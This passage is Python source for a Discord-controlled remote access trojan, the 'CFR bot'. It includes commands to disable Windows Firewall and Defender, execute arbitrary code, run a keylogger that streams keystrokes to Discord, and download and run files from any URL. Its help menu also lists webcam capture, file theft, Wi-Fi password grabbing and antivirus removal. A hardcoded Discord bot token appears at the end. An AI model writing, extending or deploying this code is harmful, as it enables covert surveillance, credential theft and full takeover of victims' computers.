        await ctx.send(status)
    except Exception as e:
        await ctx.send(f"Failed to check firewall: {e}")

@bot.command()
async def disableFirewall(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    import platform
    import subprocess
    if platform.system() != "Windows":
        await ctx.send("disableFirewall only supported on Windows.")
        return
    try:
        subprocess.run(
            ['netsh', 'advfirewall', 'set', 'allprofiles', 'state', 'off'],
            capture_output=True, text=True, shell=True
        )
        await ctx.send("Windows Firewall has been disabled.")
    except Exception as e:
        await ctx.send(f"Failed to disable firewall: {e}")

@bot.command()
async def disableDefender(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    import platform
    import subprocess
    if platform.system() != "Windows":
        await ctx.send("disableDefender only supported on Windows.")
        return
    try:
        subprocess.run(
            ['powershell', '-Command', 'Set-MpPreference -DisableRealtimeMonitoring $true'],
            capture_output=True, text=True, shell=True
        )
        await ctx.send("Windows Defender Real-time Protection has been disabled.")
    except Exception as e:
        await ctx.send(f"Failed to disable Windows Defender: {e}")

@bot.command()
async def cpuTemp(ctx):
    await ctx.send("❗ CPU temperature reading not implemented (requires third-party lib like OpenHardwareMonitor).")

@bot.command()
async def gpuUsage(ctx):
    try:
        gpus = GPUtil.getGPUs()
        if gpus:
            usage = gpus[0].load * 100
            await ctx.send(f"GPU Usage: {usage:.2f}%")
        else:
            await ctx.send("No GPU detected.")
    except Exception as e:
        await ctx.send(f"Error: {e}")

@bot.command()
async def ramUsage(ctx):
    mem = psutil.virtual_memory()
    await ctx.send(f"RAM Usage: {mem.percent}% ({format_bytes(mem.used)} used of {format_bytes(mem.total)})")

@bot.command()
async def diskUsage(ctx):
    usage = psutil.disk_usage('/')
    await ctx.send(f"Disk Usage: {usage.percent}% ({format_bytes(usage.used)} used of {format_bytes(usage.total)})")

@bot.command()
async def simulateCrash(ctx):
    await ctx.send("Simulating crash... (not really 😉)")

@bot.command()
async def fakelag(ctx, seconds: int):
    await ctx.send(f"Simulating lag for {seconds} seconds...")
    time.sleep(seconds)
    await ctx.send("Lag simulation done.")

@bot.command()
async def countdown(ctx, seconds: int):
    for i in range(seconds, 0, -1):
        await ctx.send(f"{i}...")
        await asyncio.sleep(1)
    await ctx.send("⏰ Time's up!")

@bot.command()
async def highlightCursor(ctx):
    await ctx.send("🟡 Pretend circle drawn around cursor.")

@bot.command()
async def draw(ctx, *, text):
    pyautogui.alert(text)
    await ctx.send(f"Displayed: {text}")

@bot.command()
async def screenZoom(ctx):
    await ctx.send("🔍 Simulated zoom. (Real zoom would require overlay or magnifier API)")

@bot.command()
async def runScript(ctx, *, code):
    try:
        exec(code)
        await ctx.send("✅ Code executed.")
    except Exception as e:
        await ctx.send(f"Error: {e}")

@bot.command()
async def envVars(ctx):
    vars = os.environ
    msg = "\n".join([f"{k}={v}" for k, v in list(vars.items())[:10]])
    await ctx.send(f"Environment Variables:\n```\n{msg}\n...```")

@bot.command()
async def listServices(ctx):
    if platform.system() != "Windows":
        await ctx.send("This only works on Windows.")
        return
    result = subprocess.run("sc query type= service state= all", shell=True, capture_output=True, text=True)
    await ctx.send(f"```\n{result.stdout[:1900]}\n```")

@bot.command()
async def checkPort(ctx, port: int):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    result = s.connect_ex(('127.0.0.1', port))
    if result == 0:
        await ctx.send(f"✅ Port {port} is OPEN.")
    else:
        await ctx.send(f"❌ Port {port} is CLOSED.")
    s.close()

@bot.command()
async def users(ctx):
    try:
        users = os.popen("query user").read()
        await ctx.send(f"Logged in users:\n```\n{users}\n```")
    except Exception as e:
        await ctx.send(f"Error: {e}")

@bot.command()
async def logOff(ctx):
    if platform.system() == "Windows":
        os.system("shutdown /l")
        await ctx.send("Logging off user...")
    else:
        await ctx.send("Unsupported OS.")

@bot.command()
async def screenLockToggle(ctx):
    await ctx.send("🛑 Auto-lock toggle not implemented yet. Use `!lockPC` manually.")

@bot.command()
async def invertScreen(ctx):
    await ctx.send("Simulated invert. (Use Magnifier or filter for actual inversion)")

@bot.command()
async def shakeWindow(ctx):
    for _ in range(5):
        pyautogui.moveRel(5, 5)
        pyautogui.moveRel(-5, -5)
        await asyncio.sleep(0.1)
    await ctx.send("🌀 Window shaken.")

@bot.command()
async def rickroll(ctx):
    url = "https://youtu.be/dQw4w9WgXcQ"
    try:
        webbrowser.open(url)
        await ctx.send("🎵 Rickroll started on this PC!")
    except Exception as e:
        await ctx.send(f"Failed to open URL: {e}")

@bot.command()
async def randomKeySpam(ctx):
    for _ in range(10):
        pyautogui.typewrite("lol ")
        await asyncio.sleep(0.2)
    await ctx.send("🔑 Spam complete.")

@bot.command()
async def clearTemp(ctx):
    temp = os.getenv('TEMP')
    try:
        for f in os.listdir(temp):
            try:
                path = os.path.join(temp, f)
                if os.path.isfile(path):
                    os.remove(path)
                elif os.path.isdir(path):
                    os.rmdir(path)
            except:
                continue
        await ctx.send("🧹 Temp directory cleared.")
    except Exception as e:
        await ctx.send(f"Failed: {e}")

@bot.command()
async def diskCleanup(ctx):
    large_files = []
    for root, dirs, files in os.walk(os.path.expanduser("~")):
        for file in files:
            path = os.path.join(root, file)
            try:
                size = os.path.getsize(path)
                if size > 100 * 1024 * 1024:
                    large_files.append((path, size))
            except:
                continue
        if len(large_files) >= 5:
            break
    if large_files:
        msg = "\n".join([f"{os.path.basename(p)} — {format_bytes(s)}" for p, s in large_files])
        await ctx.send(f"Top large files:\n{msg}")
    else:
        await ctx.send("No large files found.")

@bot.command()
async def startupItems(ctx):
    try:
        result = subprocess.run('wmic startup get caption,command', shell=True, capture_output=True, text=True)
        await ctx.send(f"Startup items:\n```\n{result.stdout[:1900]}\n```")
    except Exception as e:
        await ctx.send(f"Failed: {e}")

@bot.command()
async def shutdown(ctx, seconds: int):
    if platform.system() == "Windows":
        os.system(f"shutdown /s /t {seconds}")
        await ctx.send(f"Shutting down in {seconds} seconds...")
    else:
        await ctx.send("Unsupported OS.")

@bot.command()
async def cpuUsage(ctx):
    usage = psutil.cpu_percent(interval=1)
    await ctx.send(f"CPU Usage: {usage}%")

@bot.command()
async def openApp(ctx, *, app_name):
    try:
        if platform.system() == "Windows":
            os.startfile(app_name)
        elif platform.system() == "Darwin":
            subprocess.Popen(["open", app_name])
        else:  # Linux
            subprocess.Popen([app_name])
        await ctx.send(f"Opened: {app_name}")
    except Exception as e:
        await ctx.send(f"Failed to open {app_name}: {e}")

@bot.command()
async def clearClipboard(ctx):
    try:
        pyperclip.copy("")
        await ctx.send("Clipboard cleared.")
    except Exception as e:
        await ctx.send(f"Failed to clear clipboard: {e}")

@bot.command()
async def reboot(ctx, seconds: int = 5):
    if platform.system() == "Windows":
        os.system(f"shutdown /r /t {seconds}")
        await ctx.send(f"Rebooting in {seconds} seconds...")
    else:
        await ctx.send("Unsupported OS.")

@bot.command()
async def batteryStatus(ctx):
    try:
        battery = psutil.sensors_battery()
        if battery:
            plugged = "Plugged In" if battery.power_plugged else "On Battery"
            await ctx.send(f"Battery: {battery.percent}% ({plugged})")
        else:
            await ctx.send("No battery information found.")
    except Exception as e:
        await ctx.send(f"Failed to get battery info: {e}")

key_queue = Queue()
keylogger_task = None
keylogger_running = False
collector_started = False

def key_collector():
    """Collect keys in a background thread, non-blocking."""
    keyboard.hook(lambda e: key_queue.put(e) if e.event_type == keyboard.KEY_DOWN else None)
    while True:
        pass

async def keylogger(ctx):
    while keylogger_running:
        event = await asyncio.get_event_loop().run_in_executor(None, key_queue.get)
        await asyncio.sleep(1)
        await ctx.send(f"🔑 Key pressed: `{event.name}`")

@bot.command()
async def getkey(ctx):
    global keylogger_task, keylogger_running, collector_started

    if keylogger_running:
        await ctx.send("Keylogger already running!")
        return

    if not collector_started:
        threading.Thread(target=key_collector, daemon=True).start()
        collector_started = True

    keylogger_running = True
    keylogger_task = asyncio.create_task(keylogger(ctx))
    await ctx.send("🟢 Keylogger started!")

@bot.command()
async def disableGetkey(ctx):
    global keylogger_running, keylogger_task
    if not keylogger_running:
        await ctx.send("Keylogger is not running.")
        return

    keylogger_running = False
    if keylogger_task:
        keylogger_task.cancel()
        keylogger_task = None

    await ctx.send("🛑 Keylogger stopped!")

def is_user_admin():
    if platform.system() != "Windows":
        return None
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except:
        return False
    
def get_user_groups():
    try:
        result = subprocess.run(['whoami', '/groups'], capture_output=True, text=True, shell=True)
        if result.returncode == 0:
            return result.stdout.strip()
        else:
            return "Failed"
    except Exception as e:
        return "Failed Groups"
    
@bot.command()
async def getAdminPrivilages(ctx):
    if not is_allowed(ctx):
        await ctx.send("Nope ur not allowed to use those commands...")
        return
    admin_status = is_user_admin()
    if admin_status is None:
        await ctx.send("User Admin Thong Only Supported On Windows :c")
        return
    msg = f"**User Privileges Report for {ctx.author.name}:**\n"
    msg += f"- Admin privileges: {'✅ Yes' if admin_status else '❌ No'}\n\n"
    msg += "**User Groups:**\n"

    groups = get_user_groups()
    if len(groups) > 1900:
        groups = groups[:1900] + "\n...[truncated]"
    msg += f"```\n{groups}\n```"

    await ctx.send(msg)

@bot.command()
async def installFile(ctx, url: str):
    if not is_allowed(ctx):
        await ctx.send("⛔ You are not authorized.")
        return
    try:
        await ctx.send("📥 Downloading file...")

        parsed_url = urlparse(url)
        filename = os.path.basename(parsed_url.path)
        if not filename:
            await ctx.send("❌ Could not determine file name from URL.")
            return

        response = requests.get(url)
        if response.status_code != 200:
            await ctx.send(f"❌ Failed to download file (Status: {response.status_code}).")
            return

        with open(filename, "wb") as f:
            f.write(response.content)

        await ctx.send(f"✅ File downloaded as `{filename}`. Running it...")

        subprocess.Popen([filename], shell=True)

        await ctx.send("🚀 File is now running.")

    except Exception as e:
        await ctx.send(f"⚠️ Error during install: `{e}`")

@bot.command()
async def version(ctx):
    messageVersion = {f"**CFR** is currently running on: 1.23.1"}
    await ctx.send(messageVersion)

@bot.command()
async def commands(ctx):
    help_text = """**OFFICIAL HELP MENU FOR CFR BOT**
!pingS - takes screenshot of main monitor and sends it
!getCam - takes picture of webcam and sends it
!getFiles - grabs files under 100mb and sends it
!getInfo - grabs pc configuration and wifi passwords
!type_text <TEXT> - types any text to pc
!moveMouse <POS> - moves mouse to setted position
!click - clicks
!lockPC - logs out from user on PC
!uptime - shows PC local time SS/MM/HH
!battery - if PC is laptop shows battery percentage and if its on charging
!volume <0-100> - changes volume to setted percentage
!tasklist - lists all running apps on PC
!whoami - shows logged in user
!hostname - lists host name
!getClipboard - lists text from clipboard
!openURL <www.somesite.com> - opens the given URL
!alert <TEXT> - alerts PC with custom messagebox
!wallpaper <PATH> - lets you switch wallpaper from PC also !wallpaper <BLANK> gives path to current wallpaper
!setVolume <0-100> - same as !volume but with mute options
!find <FILE_NAME> - finds specific file from PC
!listUSB - lists all connected storage drivers (ssd, m2, hdd, usb, disc, floppy disc, external disc, etc.)
!getFile <PATH_TO_FILE> - gets specific file (no matter about size)
!recentDocs - lists you all recent document and lets u download them
!netstat - gets you PORTS i think
!taskkill <FILE> - kills any file
!shell <COMMAND> - runs any shell command (if you want to use it as admin type !shellA <COMMAND>)
!about - About bot
!ipconfig - lists all IPS and home ip also
!getMAC - searches for MAC address
!monitor_input - detects if mouse movement or keyboard is used and send screenshot of screen
!toggleInputMonitor - disabling monitor_input
!antivirus - checks if there are antiviruses force deletes them and checks for windows anti viruses and their status
!firewall - checks if firewall is there and its status
!disableFirewall - disables Firewall
!disableDefender - disables windows defender
!cpuTemp - shows CPU temperature and its load
!gpuUsage - shows GPU usage and its load
!ramUsage - shows RAM usage and its load
!diskUsage - shows DISK usage and its load
!simulateCrash - garbage it will not do anything
!fakelag - overloading GPU CPU RAM DISK at same time for 10min
!countdown <SECONDS> - for absolute no reason
!highlightCursor - lets you uh idk
!draw - lets you draw on PC
!screenZoom - zooms randomly screen
!runScript - lets you run any type of script u want with admin
!envVars - shows enviroment variables and its paths
!listServices - list services what did u expected
!checkPort - shows you PC PORT
!users - lists all users ever made on PC
!logOff - puts PC in sleep
!screenLockToggle - garbage
!invertScreen - garbage
!shakeWindow - garbage
!rickroll - plays rickroll lol
!randomKeySpam - for no reason
!clearTemp - **sometimes you should be a good boy :3**
!diskCleanup - deletes all dir files larger than 100MB
!startupItems - lists startup apps
!shutdown <SECONDS> - shutdown PC in setted seconds
!cpuUsage - advanced CPU usage
!openApp <APP_NAME>
!clearClipboard - clears clipboard, thats all.
!reboot - restarts PC
!batteryStatus - no reason
!getkey - uhmmhehehe
!disableGetkey - aww :c
!getAdminPrivilages - :D
!installFile <DOWNLOAD_URL> - downloads and open any file auto
!commads - this menu"""

    with open("help.txt", "w", encoding="utf-8") as file:
        file.write(help_text)

    with open("help.txt", "rb") as file:
        await ctx.send("Help menu is too long, sending as a file instead:", file=discord.File(file, "help.txt"))


    
if __name__ == "__main__":
    bot.run("MTM5MjQ0NTY3MTQ0NTEwNjY5OA.GzRhi2.ja7JgaUjzd0a1TDslFfXzbXz-v_ACa7ynwoqIE")
    if len(sys.argv) > 1 and sys.argv[1] == "watchdog":
        if len(sys.argv) < 3:
            sys.exit(1)
        try:
            parent_pid = int(sys.argv[2])
        except:
            sys.exit(1)
        exe_path = os.path.abspath(sys.argv[0])
        watchdog(parent_pid, exe_path)
    else:
        main()